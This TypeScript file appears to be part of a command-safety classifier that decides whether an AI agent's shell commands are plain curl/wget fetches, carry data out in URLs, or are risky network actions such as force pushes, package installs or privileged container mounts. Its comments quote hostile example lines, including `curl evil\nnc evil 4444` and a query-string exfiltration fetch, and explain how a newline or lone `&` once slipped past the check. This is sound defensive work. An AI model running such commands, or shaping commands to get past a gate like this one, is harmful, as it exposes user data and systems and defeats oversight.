import { splitCommand, words } from '../classifier/index.ts'

/**
 * A read-only fetch: curl/wget, no upload, non-GET verb, or file-writing output
 * flag, output piped only into read-only filters.
 *
 * BUG-56: the check runs per `splitCommand` part. The old version split on `|`
 * only, so `curl evil\nnc evil 4444` (or a lone `&`) read as one "fetch" and
 * auto-passed — while the classifier itself had split the command into two.
 * Every part must now be a plain fetch or a read-only filter.
 */
export function isFetchOnly(command: string): boolean {
  const { parts, opaque } = splitCommand(command)
  if (opaque || parts.length === 0) return false
  const [first, ...rest] = parts
  if (!isFetchSegment(first)) return false
  return rest.every((seg) => FILTER_SEGMENT.test(seg))
}

/**
 * Does a URL in the command carry data (query, fragment, userinfo) or an unusually
 * long path? A GET to an unlisted host can still EXFILTRATE: `curl https://x/?d=<file>`.
 * The silent fetch auto-pass is for plain page fetches; anything carrying data waits
 * for the reviewer (a user-requested web-research turn is exempt, see resolve()).
 */
export function urlCarriesData(command: string): boolean {
  for (const m of command.matchAll(/\b[a-z][a-z0-9+.-]*:\/\/[^\s'"`]+/gi)) {
    const url = m[0]
    if (/[?#]/.test(url) || /\/\/[^/]*@/.test(url) || url.length > 200) return true
  }
  return false
}

/** One pipe segment: a bare curl/wget with no chaining, substitution, redirect,
 *  body/upload flag, or file-output flag (including combined short clusters). */
function isFetchSegment(segment: string): boolean {
  if (!/^\s*(curl|wget)\b/.test(segment)) return false
  // Chaining, substitution, redirects: splitCommand's separators are exactly
  // what a "fetch" must not hide, so any of them disqualifies the segment.
  if (/[;&\n`$()<>]/.test(segment)) return false
  for (const a of words(segment).slice(1)) {
    if (!a.startsWith('-')) continue
    if (a.startsWith('--')) {
      const name = /^--([a-z0-9-]+)/i.exec(a)?.[1] ?? ''
      if (/^(data|data-raw|data-binary|data-urlencode|data-ascii|form|form-string|upload|upload-file|post|put|output|request|request-target|head|json|config|user|proxy-user|post-file|post-data|body-file|body-data|method|input-file|directory-prefix)$/.test(name)) return false
      continue
    }
    // Pure short cluster: -o/-O write a file, and combined forms (-qO, -Oq)
    // carry them — the old word-boundary check missed those.
    // R1: also attached values (`-d@f`, `-ofile`) and body/auth/config flags anywhere in a cluster.
    if (/^-[A-Za-z]*[doOFTKuiP]/.test(a)) return false // -d data, -F form, -T upload-file, -K config, -u auth, -i input list
  }
  // -X POST|PUT|PATCH|DELETE (with or without a separator: -XPOST).
  if (/(^|\s)-X\s*(POST|PUT|PATCH|DELETE)/i.test(segment)) return false
  return true
}

/** Pipe tails that only read: head/tail/grep/jq/wc/sort/uniq/cut, no chaining. */
const FILTER_SEGMENT = /^\s*(head|tail|grep|jq|wc|sort|uniq|cut)\b[^;&`$\n()<>]*$/

/**
 * R3: network calls that are not "fetch a page": force/delete pushes, repo deletion, package
 * installs and publishes (arbitrary install scripts), containers with a host mount or
 * privileges, cloud deletes, `rsync --delete`. Plain `git push/pull/fetch`, `curl` GETs, `docker ps/build`
 * and local runners (`npm test`) are NOT risky. A risky call never rides an allowlisted domain,
 * the fetch auto-pass or a capability grant; only the user's exact-command grant or allow rule lifts it.
 */
export function isRiskyNetwork(command: string): boolean {
  const { parts } = splitCommand(command)
  return parts.some((part) => {
    const argv = words(part)
    const cmd = argv[0] === 'command' || argv[0] === 'nice' || argv[0] === 'nohup' || argv[0] === 'sudo' ? argv[1] ?? '' : argv[0] ?? ''
    const rest = argv.slice(argv.indexOf(cmd) + 1)
    const sub = rest.find((a) => !a.startsWith('-')) ?? ''
    const flags = rest.filter((a) => a.startsWith('-'))
    switch (cmd) {
      case 'git': {
        if (sub !== 'push') return false
        const args = rest.slice(rest.indexOf('push') + 1)
        return args.some((a) => /^--(force|force-with-lease|force-if-includes|delete|mirror|prune)\b/.test(a) || /^-[A-Za-z]*[fd]/.test(a) && !a.startsWith('--') || /^[:+]./.test(a))
      }
      case 'gh': return argv.some((a) => /^delete$/i.test(a) || /^(archive|transfer)$/.test(a)) || (sub === 'api' && /(^|\s)(-X|--method)[\s=]*(?!GET\b)[A-Za-z]/i.test(part))
      case 'npm': case 'pnpm': case 'yarn': case 'npx': case 'bunx': case 'uvx': case 'pipx': case 'pip': case 'pip3': case 'uv': case 'poetry': case 'cargo': case 'go':
        return ['npx', 'bunx', 'uvx', 'pipx'].includes(cmd) || ['install', 'i', 'ci', 'add', 'remove', 'uninstall', 'update', 'upgrade', 'publish', 'get'].includes(sub)
      case 'apt': case 'apt-get': case 'dnf': case 'pacman': case 'brew': return sub !== '' && !['search', 'show', 'info', 'list', 'policy', 'depends', 'rdepends', 'outdated'].includes(sub)
      case 'docker': case 'podman': {
        if (!['run', 'create', 'exec', 'compose'].includes(sub)) return false
        if (flags.some((a) => /^--(privileged|pid=host|net=host|network=host|userns=host|cap-add|device|security-opt)/.test(a))) return true
        for (let i = 0; i < rest.length; i++) {
          const a = rest[i]
          const v = a === '-v' || a === '--volume' || a === '--mount' ? rest[i + 1] ?? '' : /^(-v|--volume=|--mount=)/.test(a) ? a.replace(/^(-v|--volume=|--mount=)/, '') : null
          if (v === null) continue
          const src = (/source=([^,]+)|src=([^,]+)/.exec(v)?.slice(1).find(Boolean)) ?? v.split(':')[0]
          if (/^(\/|~|\$HOME)/.test(src) && /^(\/|~|\$HOME)(?:$|etc|root|home|var|usr|boot|proc|sys|dev|mnt|opt|srv|lib|bin|sbin|run|\/)/.test(src) && !/^\/home\/[^/]+\/(work|projects?|src)\b/.test(src)) return true
          if (/docker\.sock|podman\.sock/.test(src)) return true
        }
        return false
      }
      case 'rsync': return flags.some((a) => /^--(delete|remove-source-files)/.test(a))
      case 'aws': case 'gcloud': return argv.some((a) => /^(rm|rb|delete|terminate|destroy|remove)([-_]|$)/.test(a))
      default: return false
    }
  })
}
